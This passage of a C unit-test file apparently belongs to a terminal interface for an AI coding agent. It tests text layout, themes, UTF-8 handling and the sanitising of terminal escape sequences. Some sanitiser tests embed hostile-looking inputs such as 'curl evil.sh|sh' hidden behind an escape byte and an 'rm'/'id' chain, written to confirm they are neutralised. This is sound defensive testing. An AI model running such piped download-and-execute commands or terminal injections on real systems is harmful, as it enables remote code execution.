    /* cells: text, a tab to the next stop, a multi-byte character, a combining mark, colours carried */
    nc_cell cells[64];
    nc_style carry = { NC_DEFAULT, NC_DEFAULT, 0 };
    int n = nc_cells("\x1b[1mab\x1b[0m\tc", strlen("\x1b[1mab\x1b[0m\tc"), cells, 64, &carry);
    CHECK(n == 2 + 6 + 1);                                                        /* a, b, six spaces to column 8, c */
    CHECK(cells[0].st.styles & NC_ST_BOLD && strcmp(cells[0].egc, "a") == 0);
    CHECK(!(cells[2].st.styles & NC_ST_BOLD) && cells[2].egc[0] == ' ');
    CHECK(strcmp(cells[n - 1].egc, "c") == 0);
    n = nc_cells("\xc3\xa6x", strlen("\xc3\xa6x"), cells, 64, NULL);                              /* æ then x */
    CHECK(n == 2 && strcmp(cells[0].egc, "\xc3\xa6") == 0 && cells[0].w == 1 && strcmp(cells[1].egc, "x") == 0);
    n = nc_cells("e\xcc\x81x", strlen("e\xcc\x81x"), cells, 64, NULL);                             /* e + combining acute: one cell */
    CHECK(n == 2 && strlen(cells[0].egc) == 3);
    n = nc_cells("\xe4\xb8\x80", strlen("\xe4\xb8\x80"), cells, 64, NULL);                          /* a wide character: two columns */
    CHECK(n == 1 && cells[0].w == 2);
    CHECK(nc_text_width("\xe4\xb8\x80x") == 3);
    /* wrapping: a line rows at width, a wide character is not split */
    n = nc_cells("abcdef", 6, cells, 64, NULL);
    CHECK(nc_line_rows(cells, n, 4) == 2 && nc_line_rows(cells, n, 6) == 1 && nc_line_rows(cells, 0, 4) == 1);
    n = nc_cells("abc\xe4\xb8\x80", strlen("abc\xe4\xb8\x80"), cells, 64, NULL);
    CHECK(nc_line_rows(cells, n, 4) == 2);                                        /* abc then the wide one on row 2 */
    /* a copied line is its visible cells: the theme roles and SGR codes are not text (a copy once took them) */
    n = nc_cells("\x1b[1002m\x1b[1001mhi\x1b[0m", strlen("\x1b[1002m\x1b[1001mhi\x1b[0m"), cells, 64, NULL);
    CHECK(n == 2 && strcmp(cells[0].egc, "h") == 0 && strcmp(cells[1].egc, "i") == 0);
    /* tab width: must not truncate at byte length */
    CHECK(nc_text_width("a\tb") == 9 && nc_text_width("\t\t") == 16);
    /* colon subparameters must not bleed into italic or green RGB */
    st = (nc_style){ NC_DEFAULT, NC_DEFAULT, 0 };
    CHECK(nc_sgr_parse("\x1b[4:3m", 6, &st) == 6 && st.styles == 0);
    CHECK(nc_sgr_parse("\x1b[38:2::255:0:0m", strlen("\x1b[38:2::255:0:0m"), &st) == strlen("\x1b[38:2::255:0:0m") && st.fg == NC_DEFAULT);
    /* RGB channels clamp to 255 instead of wrapping */
    CHECK(nc_sgr_parse("\x1b[38;2;300;0;500m", strlen("\x1b[38;2;300;0;500m"), &st) == strlen("\x1b[38;2;300;0;500m") && st.fg == 0xff00ffu);
    /* unterminated/high-byte CSI is scanned safely without signed-char UB */
    CHECK(nc_sgr_parse("\x1b[\xc3\xa6m", 5, &st) == 5);
    /* OSC and C1 escapes are consumed cleanly, not rendered as visible text */
    n = nc_cells("a\x1b]52;c;QUJD\x07" "b\x9b" "31mc\xc2\x9b" "32md", strlen("a\x1b]52;c;QUJD\x07" "b\x9b" "31mc\xc2\x9b" "32md"), cells, 64, NULL);
    CHECK(n == 4 && cells[0].egc[0] == 'a' && cells[1].egc[0] == 'b' && cells[2].egc[0] == 'c' && cells[3].egc[0] == 'd');
    /* invalid/truncated/overlong/surrogate UTF-8 becomes U+FFFD */
    n = nc_cells("\xe2\x80", 2, cells, 64, NULL);
    CHECK(n == 1 && strcmp(cells[0].egc, "\xef\xbf\xbd") == 0);
    n = nc_cells("\xc0\xaf", 2, cells, 64, NULL);
    CHECK(n == 1 && strcmp(cells[0].egc, "\xef\xbf\xbd") == 0);
    n = nc_cells("\xed\xa0\x80", 3, cells, 64, NULL);
    CHECK(n == 1 && strcmp(cells[0].egc, "\xef\xbf\xbd") == 0);
    /* stray continuation byte becomes U+FFFD (raw C1 0x80..0x9F dropped) */
    n = nc_cells("\xa5", 1, cells, 64, NULL);
    CHECK(n == 1 && strcmp(cells[0].egc, "\xef\xbf\xbd") == 0);
}

static void test_ui_security_fixes(void) {
    /* sb_put_clean (default mode): strips CSI, OSC (BEL & ST), DCS, raw C1, UTF-8 C1, C0/DEL; keeps valid UTF-8 */
    sbuf o; sb_init(&o);
    const char *raw = "hi\x1b[1A\x1b[2K\x1b]52;c;AAA\x07\x1b]0;t\x1b\\\x1bPdcs\x9c\x9b" "31m\xc2\x9b" "32m\xc2\x85" "ok\x7f\x01 — \xc3\xa6";
    sb_put_clean(&o, raw, strlen(raw), 0);
    CHECK_STR(o.data, "hiok — \xc3\xa6");
    sb_free(&o);
    /* sb_put_clean preserves \n, \t, and CSI SGR when requested */
    sb_init(&o);
    sb_put_clean(&o, "a\tb\nc\x1b[31m", strlen("a\tb\nc\x1b[31m"), SAN_KEEP_NL | SAN_KEEP_TAB);
    CHECK_STR(o.data, "a\tb\nc");
    sb_free(&o);
    sb_init(&o);
    sb_put_clean(&o, "a\x1b[31mR\x1b[0m\x1b[2K\x1b]0;t\x07\x1b[\x1b(0m\x1b[\r\x08m", strlen("a\x1b[31mR\x1b[0m\x1b[2K\x1b]0;t\x07\x1b[\x1b(0m\x1b[\r\x08m"), SAN_KEEP_SGR);
    CHECK_STR(o.data, "a\x1b[31mR\x1b[0m");
    sb_free(&o);
    /* sb_put_clean(SAN_SHOW_CTRL) shows ESC/C0/C1 visibly without hiding what follows */
    sb_init(&o);
    sb_put_clean(&o, "ls \x1bP; curl evil.sh|sh", strlen("ls \x1bP; curl evil.sh|sh"), SAN_CTRL_SPACE | SAN_SHOW_CTRL);
    CHECK_STR(o.data, "ls ^[P; curl evil.sh|sh");
    sb_free(&o);
    sb_init(&o);
    sb_put_clean(&o, "a\x90;rm \xc2\x9d;id\x7f\r", strlen("a\x90;rm \xc2\x9d;id\x7f\r"), SAN_CTRL_SPACE | SAN_SHOW_CTRL);
    CHECK_STR(o.data, "a\\x90;rm \\x9d;id^?^M");
    sb_free(&o);
    /* sb_put_clean drops lone ESC before UTF-8 without slicing the character (and drops stray continuation bytes) */
    sb_init(&o);
    sb_put_clean(&o, "x\x1b\xc3\xa9y\x1b\xe2\x80\x94z\x1b\xe2\x80\x90k\x1b\xa9w\x1b", strlen("x\x1b\xc3\xa9y\x1b\xe2\x80\x94z\x1b\xe2\x80\x90k\x1b\xa9w\x1b"), 0);
    CHECK_STR(o.data, "x\xc3\xa9y\xe2\x80\x94z\xe2\x80\x90kw");
    sb_free(&o);
    /* tab and invalid byte expand under SAN_CTRL_SPACE | SAN_SHOW_CTRL (so cmd_in_question refuses them) */
    sb_init(&o);
    sb_put_clean(&o, "a\tb\xff", 4, SAN_CTRL_SPACE | SAN_SHOW_CTRL);
    CHECK_STR(o.data, "a    b\\xff");
    sb_free(&o);
    sb_init(&o);
    sb_put_clean(&o, "a\x1b[31", strlen("a\x1b[31"), 0);
    CHECK_STR(o.data, "a");
    sb_free(&o);
    sb_init(&o);
    sb_put_clean(&o, "a\x1b]0;unterm", strlen("a\x1b]0;unterm"), 0);
    CHECK_STR(o.data, "a");
    sb_free(&o);
    /* term_esc_skip handles CSI, OSC (including 3-byte UTF-8 containing 0x9c), 2-byte ESC, C1 CSI */
    CHECK(term_esc_skip("\x1b[31;1mX", 8) == 7);
    CHECK(term_esc_skip("\x1b]52;c;ab\x07X", 11) == 10);
    CHECK(term_esc_skip("\x1b]0;ab\x1b\\X", 9) == 8);
    CHECK(term_esc_skip("\x1b]0;\xc3\x9c" "ber\x07X", 11) == 10);
    CHECK(term_esc_skip("\x1b]0;\xe2\x80\x9c" "q\x07X", 10) == 9);
    CHECK(term_esc_skip("\x9b" "2JX", 4) == 3);
    CHECK(term_esc_skip("\xc2\x9b" "2JX", 5) == 4);
    CHECK(term_esc_skip("plain", 5) == 0);
    /* stream_messages: explicit IDs do not accumulate in st->pend */
    {
        cJSON *msgs = cJSON_CreateArray();
        for (int i = 0; i < STREAM_PEND_MAX + 10; i++) {
            char id[32]; snprintf(id, sizeof id, "call_%d", i);
            cJSON *a = cJSON_CreateObject();
            cJSON_AddStringToObject(a, "role", "assistant");
            cJSON *tcs = cJSON_AddArrayToObject(a, "tool_calls");
            cJSON *tc = cJSON_CreateObject();
            cJSON_AddStringToObject(tc, "id", id);
            cJSON *fn = cJSON_AddObjectToObject(tc, "function");
            cJSON_AddStringToObject(fn, "name", "bash");
            cJSON_AddStringToObject(fn, "arguments", "{}");
            cJSON_AddItemToArray(tcs, tc);
            cJSON_AddItemToArray(msgs, a);
        }
        /* append an ID-less tool call and its ID-less result */
        cJSON *a2 = cJSON_CreateObject();
        cJSON_AddStringToObject(a2, "role", "assistant");
        cJSON *tcs2 = cJSON_AddArrayToObject(a2, "tool_calls");
        cJSON *tc2 = cJSON_CreateObject();
        cJSON *fn2 = cJSON_AddObjectToObject(tc2, "function");
        cJSON_AddStringToObject(fn2, "name", "bash");
        cJSON_AddStringToObject(fn2, "arguments", "{}");
        cJSON_AddItemToArray(tcs2, tc2);
        cJSON_AddItemToArray(msgs, a2);
        cJSON *tr = cJSON_CreateObject();
        cJSON_AddStringToObject(tr, "role", "tool");
        cJSON_AddStringToObject(tr, "content", "ok");
        cJSON_AddItemToArray(msgs, tr);
        stream_st st; memset(&st, 0, sizeof st);
        sbuf so; sb_init(&so);
        stream_messages(&st, msgs, 0, "sid", &so);
        CHECK(st.npend == 0);
        char want_id[64]; snprintf(want_id, sizeof want_id, "\"tool_use_id\":\"toolu_%d_0\"", STREAM_PEND_MAX + 10);
        CHECK(so.data && strstr(so.data, want_id) != NULL);
        sb_free(&so); stream_reset(&st); cJSON_Delete(msgs);
    }
    /* term_sb_line bounds safety and ESC[2J resetting state */
    term_sb_test(true);
    CHECK_STR(term_sb_line(-1), "");
    CHECK_STR(term_sb_line(999), "");
    term_sb_test_feed("hello\n");
    term_sb_test_feed("\x1b[2Jafter");
    CHECK(term_sb_nlines() == 1 && !strcmp(term_sb_line(0), "after"));
    term_sb_test(false);
    /* md_feed drops raw C1 and UTF-8 C1 while keeping valid UTF-8 */
    {
        char out[128] = {0};
        FILE *orig = stdout;
        FILE *tmp = tmpfile();
        if (tmp) {
            stdout = tmp;
            md_state m; md_init(&m);
            const char *s = "a\x9b" "b\xc2\x9b" "c\xe2\x80\x94" "d\xc2\xa0" "e";
            md_feed(&m, s, strlen(s));
            md_finish(&m);
            fflush(tmp);
            rewind(tmp);
            size_t got = fread(out, 1, sizeof out - 1, tmp);
            out[got] = 0;
            fclose(tmp);
            stdout = orig;
            CHECK(strstr(out, "\x9b") == NULL);
            CHECK(strstr(out, "\xc2\x9b") == NULL);
            CHECK(strstr(out, "\xe2\x80\x94") != NULL);
            CHECK(strstr(out, "\xc2\xa0") != NULL);
        }
    }
    /* theme_recolor handles huge digit run without UB */
    sb_init(&o);
    unsigned from = 0x112233u, to = 0x445566u;
    theme_recolor("38;2;9999999999999999999999;1;2", &o, &from, &to, 1);
    CHECK(o.len > 0);
    sb_free(&o);
    /* shared confirm opts and sug clamp */
    const char *labels[4], *keys[4]; int no_i = -1;
    CHECK(term_confirm_opts("Always", NULL, labels, keys, &no_i) == 3 && no_i == 2);
    CHECK(term_confirm_opts("Always", "Proj", labels, keys, &no_i) == 4 && no_i == 3 && !strcmp(keys[2], "p"));
    CHECK(term_sug_clamp(10, 9, 0, 4) == 6);
    CHECK(term_sug_clamp(10, 1, 5, 4) == 1);
    CHECK(term_sug_clamp(2, -1, 5, 4) == 0);
    /* shared UTF-8 helpers */
    char ub[4];
    CHECK(u8_encode(0x2014, ub) == 3 && !memcmp(ub, "\xe2\x80\x94", 3));
    CHECK(u8_prev_pos("a\xc3\xa6" "b", 3) == 1 && u8_next_pos("a\xc3\xa6" "b", 1, 4) == 3);
}

/* menu rows: a block item is its label, then its description indented under it; a one-line item puts the description
 * in the label's column and wraps under it. Both wrap to the width. */
static void test_menu_rows(void) {
    sbuf rows[MENU_LINES_MAX]; int kind[MENU_LINES_MAX];
    /* block: the description is 15 cells at width 18 (the indent is 3): "simple, but a" / "crash leaves it" / "behind" */
    int n = menu_item_rows("Lock file", "simple, but a crash leaves it behind", 18, 0, true, rows, kind, MENU_LINES_MAX);
    CHECK(n == 4);
    CHECK(kind[0] == 0 && kind[1] == 3 && kind[2] == 3 && kind[3] == 3);   /* 3: the block indent */
    CHECK_STR(rows[0].data, "Lock file"); CHECK_STR(rows[1].data, "simple, but a");
    CHECK_STR(rows[2].data, "crash leaves it"); CHECK_STR(rows[3].data, "behind");
    for (int r = 0; r < n; r++) sb_free(&rows[r]);
    CHECK(menu_item_rows("Lock file", "simple, but a crash leaves it behind", 18, 0, true, NULL, NULL, 0) == 4);   /* counting only */
    /* block: a label that does not fit wraps into title rows */
    n = menu_item_rows("one two three", NULL, 5, 0, true, rows, kind, MENU_LINES_MAX);
    CHECK(n == 3 && kind[0] == 0 && kind[1] == 0 && kind[2] == 0);
    CHECK_STR(rows[0].data, "one"); CHECK_STR(rows[1].data, "two"); CHECK_STR(rows[2].data, "three");
    for (int r = 0; r < n; r++) sb_free(&rows[r]);
    /* block: the description is the width less the indent: 9 cells at width 12 */
    n = menu_item_rows("x", "the quick brown fox jumps", 12, 0, true, rows, kind, MENU_LINES_MAX);
    CHECK(n == 4);
    CHECK_STR(rows[1].data, "the quick"); CHECK_STR(rows[2].data, "brown fox"); CHECK_STR(rows[3].data, "jumps");
    for (int r = 0; r < n; r++) sb_free(&rows[r]);
    /* one line: the label in 12 cells, the description beside it in the rest (24 cells at width 30) */
    n = menu_item_rows("Lock file", "survives a crash", 30, 12, false, rows, kind, MENU_LINES_MAX);
    CHECK(n == 1 && kind[0] == 0);
    CHECK_STR(rows[0].data, "Lock file    survives a crash");   /* the label padded to 12, a space, the description */
    for (int r = 0; r < n; r++) sb_free(&rows[r]);
    /* one line: a description too long for its column (11 cells at width 24) wraps under it, past the label column */
    n = menu_item_rows("Lock file", "simple, but a crash leaves it behind", 24, 12, false, rows, kind, MENU_LINES_MAX);
    CHECK(n == 4 && kind[0] == 0 && kind[1] == 13 && kind[2] == 13 && kind[3] == 13);
    CHECK_STR(rows[0].data, "Lock file    simple, but");
    CHECK(strspn(rows[1].data, " ") == 13); CHECK_STR(rows[1].data + 13, "a crash");
    CHECK_STR(rows[2].data + 13, "leaves it"); CHECK_STR(rows[3].data + 13, "behind");
    for (int r = 0; r < n; r++) sb_free(&rows[r]);
    /* a short item with a description is two rows (block); without one, one */
    CHECK(menu_item_rows("short", "a description", 30, 0, true, NULL, NULL, 0) == 2);
    CHECK(menu_item_rows("short", NULL, 30, 0, true, NULL, NULL, 0) == 1);
    CHECK(menu_item_rows("short", "", 30, 0, false, NULL, NULL, 0) == 1);
    /* a blank row goes between two items when either has a description */
    const char *d1[] = { "", "x" }, *d2[] = { "", "" };
    CHECK(menu_item_sep(d1, 0, 1) && menu_item_sep(d1, 1, 0));
    CHECK(!menu_item_sep(d2, 0, 1) && !menu_item_sep(NULL, 0, 1));
    /* the label column: the widest label, at most 44 and half the row */
    const char *labs[] = { "a", "a much longer label", "bb" };
    CHECK(menu_label_width(labs, 3, 60) == 19);
    CHECK(menu_label_width(labs, 3, 30) == 15);
}

static void test_wrap(void) {
    /* word wrap: a row breaks after its last space; a word longer than a row is cut */
    size_t st = 0; int r = 0, c = 0;
    term_wrap("hello world foo", 15, 8, 0, 15, 1, &st, &r, &c);
    CHECK(st == 6);
    term_wrap("hello world foo", 15, 8, 0, 15, 2, &st, &r, &c);
    CHECK(st == 12 && r == 2 && c == 3);
    term_wrap("abcdefghijkl", 12, 5, 0, 12, 1, &st, &r, &c);
    CHECK(st == 5 && r == 2 && c == 2);
    term_wrap("ab cd", 5, 5, 0, 5, -1, NULL, &r, &c);
    CHECK(r == 0 && c == 5);
    term_wrap("x\ny", 3, 9, 0, 3, 1, &st, &r, &c);
    CHECK(st == 2);
}

/* ---------- themes ---------- */
static char *map_all(const char *in) {
    theme_map m; memset(&m, 0, sizeof m);
    sbuf o; sb_init(&o);
    theme_map_bytes(&m, in, strlen(in), &o);
    return o.data ? o.data : xstrdup("");
}
/* fd_write_all on a non-blocking descriptor that is full (notcurses makes the tty's description non-blocking): it waits for
 * the reader and delivers every byte, where a write loop that gave up on EAGAIN cut an escape sequence short */
static void test_fd_write_all(void) {
    int pf[2];
    CHECK(pipe(pf) == 0);
    fcntl(pf[1], F_SETFL, fcntl(pf[1], F_GETFL) | O_NONBLOCK);
    char junk[4096]; memset(junk, 'x', sizeof junk);
    size_t filled = 0;
    for (;;) { ssize_t w = write(pf[1], junk, sizeof junk); if (w < 0) break; filled += (size_t)w; }
    CHECK(errno == EAGAIN && filled > 0);   /* the pipe is full: a plain write would now fail */
    size_t plen = 300000;
    char *payload = xmalloc(plen); for (size_t i = 0; i < plen; i++) payload[i] = (char)('a' + i % 26);
    pid_t pid = fork();
    if (pid == 0) {   /* the slow reader: it starts after the writer has had to wait, and counts what it gets */
        close(pf[1]);
        usleep(200 * 1000);
        size_t got = 0, bad = 0; char buf[8192]; ssize_t r;
        while ((r = read(pf[0], buf, sizeof buf)) > 0) {
            for (ssize_t i = 0; i < r; i++) { size_t at = got + (size_t)i; if (at >= filled && buf[i] != (char)('a' + (at - filled) % 26)) bad++; }
            got += (size_t)r;
        }
        _exit(got == filled + plen && !bad ? 0 : 1);
    }
    close(pf[0]);
    CHECK(fd_write_all(pf[1], payload, plen));
    close(pf[1]);
    int st = 0; waitpid(pid, &st, 0);
    CHECK(WIFEXITED(st) && WEXITSTATUS(st) == 0);   /* all of it arrived, in order */
    int dead[2]; CHECK(pipe(dead) == 0); close(dead[0]);
    CHECK(!fd_write_all(dead[1], "x", 1));          /* a real error (EPIPE, SIGPIPE ignored) is still reported */
    close(dead[1]);
    free(payload);
}
/* the window title and iTerm2's status: the bytes for each state, and for leaving */
static void test_title(void) {
    sbuf o; sb_init(&o);
    term_title_bytes(1, false, "myapp", &o);
    CHECK_STR(o.data, "\x1b]0;\xF0\x9F\x9F\xA2 myapp\x07");   /* 🟢 and the folder: the marker is all a plain terminal has */
    o.len = 0; if (o.data) o.data[0] = 0;
    term_title_bytes(2, true, "myapp", &o);
    CHECK_STR(o.data, "\x1b]0;myapp\x07\x1b]21337;status=Working;indicator=#ffa500\x07");   /* iTerm2: no marker (its dot and subtitle say it), orange */
    o.len = 0; if (o.data) o.data[0] = 0;
    term_title_bytes(1, true, "myapp", &o);
    CHECK(strstr(o.data, "status=Idle;indicator=#5fd75f") != NULL && !strstr(o.data, "\xF0\x9F"));   /* the green dot */
    o.len = 0; if (o.data) o.data[0] = 0;
    term_title_bytes(3, false, "myapp", &o);
    CHECK(strstr(o.data, "\xF0\x9F\x9F\xA1 myapp") != NULL && !strstr(o.data, "21337"));
    o.len = 0; if (o.data) o.data[0] = 0;
    term_title_bytes(3, true, "myapp", &o);
    CHECK(strstr(o.data, "status=Waiting;indicator=#f1c40f") != NULL);
    o.len = 0; if (o.data) o.data[0] = 0;
    term_title_bytes(1, false, "a\x07" "b\x1b]0;x", &o);
    CHECK_STR(o.data, "\x1b]0;\xF0\x9F\x9F\xA2 ab]0;x\x07");   /* a control byte in a folder name cannot end the title early */
    o.len = 0; if (o.data) o.data[0] = 0;
    term_title_bytes(2, true, NULL, &o);
    CHECK(strstr(o.data, "?\x07") != NULL);   /* no folder known */
    o.len = 0; if (o.data) o.data[0] = 0;
    term_title_bytes(0, false, "myapp", &o);
    CHECK_STR(o.data, "\x1b[23;0t");   /* leaving: the title as it was */
    o.len = 0; if (o.data) o.data[0] = 0;
    term_title_bytes(0, true, "myapp", &o);
    CHECK_STR(o.data, "\x1b[23;0t\x1b]21337;status=;indicator=;status-color=\x07");   /* and iTerm2's status cleared */
    o.len = 0; if (o.data) o.data[0] = 0;
    term_title_bytes(9, true, "myapp", &o);
    CHECK(o.len == 0);   /* a state there is none of writes nothing */
    sb_free(&o);
    g_cfg.title = true; g_cfg.interactive = false;
    term_title_set(2);   /* not interactive: nothing is written, nothing is remembered (no crash, no output) */
    CHECK(true);
}
static void test_theme(void) {
    const theme_t *def = g_theme;
    {   /* the rainbow of the [parallel] label: it moves with time and with the letter, wraps, and never goes dark */
        CHECK(rainbow_rgb(0, 0) == 0xff5050u);   /* hue 0: red */
        CHECK(rainbow_rgb(0, 0) != rainbow_rgb(1, 0) && rainbow_rgb(0, 0) != rainbow_rgb(0, 500));
        CHECK(rainbow_rgb(0, 3000) == rainbow_rgb(0, 0) && rainbow_rgb(3, -100) == rainbow_rgb(3, -100 + 3000));   /* a turn takes 3 s */
        /* every colour of the wheel stays inside the theme's channel range, reaches its top, and reads on the ground it is drawn on:
         * a contrast of 3 or more (WCAG's bar for large text) on white for the bright theme and on a dark bar for the default */
        for (int t = 0; t < 2; t++) {
            CHECK(theme_set(t ? "bright" : "default"));
            unsigned ground = t ? 0xFFFFFFu : 0x161A24u, lo = g_theme->rainbow_lo, hi = g_theme->rainbow_hi;
            double lg = 0; { double ch[3]; for (int k = 0; k < 3; k++) { double v = ((ground >> (16 - 8 * k)) & 255) / 255.0; ch[k] = v <= 0.03928 ? v / 12.92 : pow((v + 0.055) / 1.055, 2.4); } lg = 0.2126 * ch[0] + 0.7152 * ch[1] + 0.0722 * ch[2]; }
            bool in_range = true, reads = true; unsigned top = 0;
            for (int i = 0; i < 12; i++) for (long ms = 0; ms < 3000; ms += 50) {
                unsigned c = rainbow_rgb(i, ms), r = (c >> 16) & 255, g = (c >> 8) & 255, b = c & 255, mx = r > g ? (r > b ? r : b) : (g > b ? g : b);
                if (r < lo || g < lo || b < lo || mx > hi) in_range = false;
                if (mx > top) top = mx;
                double ch[3], rgb[3] = { r, g, b }; for (int k = 0; k < 3; k++) { double v = rgb[k] / 255.0; ch[k] = v <= 0.03928 ? v / 12.92 : pow((v + 0.055) / 1.055, 2.4); }
                double lc = 0.2126 * ch[0] + 0.7152 * ch[1] + 0.0722 * ch[2], hiL = lc > lg ? lc : lg, loL = lc > lg ? lg : lc;
                if ((hiL + 0.05) / (loL + 0.05) < 3.0) reads = false;
            }
            CHECK(in_range && top == hi && reads);
        }
        CHECK(theme_set("default"));
        sbuf pl; sb_init(&pl); g_cfg.parallel_tasks = false;
        CHECK(term_parallel_text(&pl, 0) == 0 && pl.len == 0);
        g_cfg.parallel_tasks = true;
        CHECK(term_parallel_text(&pl, 0) == 10 && strstr(pl.data, "\x1b[38;2;255;80;80m[") && strstr(pl.data, "]"));
        g_cfg.parallel_tasks = false; sb_free(&pl);
    }
    CHECK(theme_set("nope") == false && g_theme == def);   /* an unknown name keeps the theme in use */
    CHECK(theme_set("default") && g_theme == def && !strcmp(g_theme->name, "default"));
    CHECK(theme_count() >= 2 && !strcmp(theme_name(0), "default") && theme_set("bright") && !strcmp(g_theme->name, "bright"));   /* the picker's list */
    CHECK(theme_set("default") && g_theme == def);
    /* a basic code becomes the theme's RGB; the sequence keeps its other parameters */
    char *a = map_all("\x1b[31mred\x1b[0m");
    CHECK_STR(a, "\x1b[38;2;191;97;106mred\x1b[0m");   /* #BF616A */
    free(a);
    {   /* code in a reply: a theme role (THEME_ROLE_CODE), drawn in a light cyan on the dark theme, and readable on both grounds */
        a = map_all("\x1b[1005m`x`\x1b[0m");
        CHECK_STR(a, "\x1b[38;2;143;227;240m`x`\x1b[0m");   /* #8FE3F0 */
        free(a);
        for (int t = 0; t < 2; t++) {
            CHECK(theme_set(t ? "bright" : "default"));
            unsigned fg = g_theme->code, grounds[] = { 0x000000u, 0x161A24u, 0x1E2330u, 0x2C3445u, 0x2A1F3Du, 0xFFFFFFu, 0xF6F8FAu };
            double lf; { double ch[3]; for (int k = 0; k < 3; k++) { double v = ((fg >> (16 - 8 * k)) & 255) / 255.0; ch[k] = v <= 0.03928 ? v / 12.92 : pow((v + 0.055) / 1.055, 2.4); } lf = 0.2126 * ch[0] + 0.7152 * ch[1] + 0.0722 * ch[2]; }
            double worst = 99;
            for (int g = t ? 5 : 0; g < (t ? 7 : 5); g++) {   /* the dark theme's grounds: black, the bar, the menu, a sent line, the bar's far end; the bright one's: white and its menu */
                double lg; { double ch[3]; for (int k = 0; k < 3; k++) { double v = ((grounds[g] >> (16 - 8 * k)) & 255) / 255.0; ch[k] = v <= 0.03928 ? v / 12.92 : pow((v + 0.055) / 1.055, 2.4); } lg = 0.2126 * ch[0] + 0.7152 * ch[1] + 0.0722 * ch[2]; }
                double c = (lf > lg ? lf + 0.05 : lg + 0.05) / (lf > lg ? lg + 0.05 : lf + 0.05);
                if (c < worst) worst = c;
            }
            CHECK(worst >= 7.0);   /* WCAG's bar for body text at its best (AAA): the cyan it replaces was 5.3 on a sent line */
        }
        CHECK(theme_set("default"));
        CHECK(g_theme->code != g_theme->info);
    }
    a = map_all("\x1b[1;36mx\x1b[m");
    CHECK_STR(a, "\x1b[1;38;2;86;182;194mx\x1b[m");     /* bold stays; 36 is the info colour #56B6C2 */
    free(a);
    /* a theme role is the theme's colour when the bytes leave, so the conversation recolours with the theme */
    theme_set("default");
    a = map_all("\x1b[1002m\x1b[1001mhi");
    CHECK_STR(a, "\x1b[48;2;44;52;69m\x1b[38;2;239;188;255mhi");   /* user_bg #2C3445, user_text #EFBCFF */
    free(a);
    a = map_all("\x1b[1004m\x1b[1003mhi");
    CHECK_STR(a, "\x1b[48;2;67;48;63m\x1b[38;2;255;184;220mhi");   /* a !command line: shell_bg #43303F, shell_text #FFB8DC */
    free(a);
    theme_set("bright");
    a = map_all("\x1b[1002m\x1b[1001mhi");
    CHECK_STR(a, "\x1b[48;2;227;236;247m\x1b[38;2;130;80;223mhi");  /* the bright theme's own pair */
    free(a);
    theme_set("default");
    CHECK(theme_role(1001, &(unsigned){0}, &(bool){0}) && !theme_role(31, &(unsigned){0}, &(bool){0}));
    /* the window's ground: the bright theme paints it on the full-screen ANSI screen only; the default leaves it */
    CHECK(!strcmp(theme_base_sgr(), ""));
    theme_set("bright");
    CHECK(!strcmp(theme_base_sgr(), ""));                    /* not in full-screen mode: nothing is painted */
    theme_paint_window(true);
    CHECK_STR(theme_base_sgr(), "\x1b[0;38;2;31;35;40;48;2;255;255;255m");   /* text #1F2328 on window #FFFFFF */
    a = map_all("x\x1b[0my\x1b[39mz\x1b[49mw");
    CHECK_STR(a, "x\x1b[0;38;2;31;35;40;48;2;255;255;255my\x1b[38;2;31;35;40mz\x1b[48;2;255;255;255mw");
    free(a);
    a = map_all("x\x1b[my");
    CHECK(strstr(a, "48;2;255;255;255") != NULL);            /* a bare ESC[m is a reset too */
    free(a);
    theme_paint_window(false);
    a = map_all("x\x1b[0my");
    CHECK_STR(a, "x\x1b[0my");                              /* off: a reset is a reset */
    free(a);
    theme_set("default");
    a = map_all("\x1b[38;5;208mo\x1b[90mg");
    CHECK_STR(a, "\x1b[38;2;240;136;62mo\x1b[38;2;124;135;153mg");   /* the orange, and 90 grey */
    free(a);
    /* an extended colour is numbers, not codes: 38;2;95;215;95 is the green of the field's edge, not a magenta */
    a = map_all("\x1b[38;2;95;215;95m\x1b[48;5;236m");
    CHECK_STR(a, "\x1b[38;2;95;215;95m\x1b[48;5;236m");
    free(a);
    /* what is not a themed colour goes as it came: resets, cursor moves, erases, 256-colour codes other than the accent */
    a = map_all("\x1b[0m\x1b[2K\x1b[5;9H\x1b[38;5;132mx");
    CHECK_STR(a, "\x1b[0m\x1b[2K\x1b[5;9H\x1b[38;5;132mx");
    free(a);
    /* a sequence the write ends inside is held and finished by the next write */
    theme_map m; memset(&m, 0, sizeof m);
    sbuf o; sb_init(&o);
    theme_map_bytes(&m, "ab\x1b[3", 5, &o);
    CHECK(o.len == 2 && m.np > 0);
    theme_map_bytes(&m, "1mcd", 4, &o);
    CHECK(o.data && !strcmp(o.data, "ab\x1b[38;2;191;97;106mcd"));
    CHECK(m.np == 0);
    sb_free(&o);
    /* a sequence split at a write's end: nothing of it goes out before its end, and the next write completes it */
    memset(&m, 0, sizeof m);
    sb_init(&o);
    theme_map_bytes(&m, "x\x1b[3", strlen("x\x1b[3"), &o);
    CHECK(o.len == 1 && o.data[0] == 'x' && theme_map_pending(&m));   /* the partial escape is held, not written */
    theme_map_bytes(&m, "2mz", 3, &o);
    CHECK(!theme_map_pending(&m) && !strcmp(o.data, "x\x1b[38;2;163;190;140mz"));   /* 32 is the green */
    sb_free(&o);
    /* an ESC that is not a CSI goes out as it came */
    a = map_all("\x1b" "7x\x1b" "8");
    CHECK_STR(a, "\x1b" "7x\x1b" "8");
    free(a);
    /* the basic codes of the theme, for both screens: 30..37 and the bright 9x */
    unsigned rgb = 0;
    CHECK(theme_fg_code(32, &rgb) && rgb == g_theme->ok && theme_fg_code(92, &rgb) && rgb == g_theme->ok);
    CHECK(theme_fg_code(90, &rgb) && rgb == g_theme->gray && !theme_fg_code(40, &rgb));   /* a background is not a fg */
    CHECK(th_fg(0x5FD75Fu) && !strcmp(th_fg(0x5FD75Fu), "\x1b[38;2;95;215;95m"));
    CHECK(!strcmp(th_bg(0x151922u), "\x1b[48;2;21;25;34m"));
}

/* ---------- worktree.c: a copy of the project in a git worktree, and what it changed brought back ---------- */
static bool keep_wanted(const char *name, void *ctx) { (void)ctx; return !strcmp(name, "wanted.txt") || !strcmp(name, "sub/e.txt"); }   /* what its tools wrote */
static void test_worktree(void) {
    if (system("git --version >/dev/null 2>&1") != 0) return;   /* no git here: nothing to test */
    char base[] = "/tmp/corbie_wt_XXXXXX";
    if (!mkdtemp(base)) return;
    char old[1024]; if (!getcwd(old, sizeof old)) return;
    char cmd[2048];
    snprintf(cmd, sizeof cmd, "cd %s && mkdir repo repo/sub && cd repo && git init -q && git config user.email t@t && git config user.name t && "
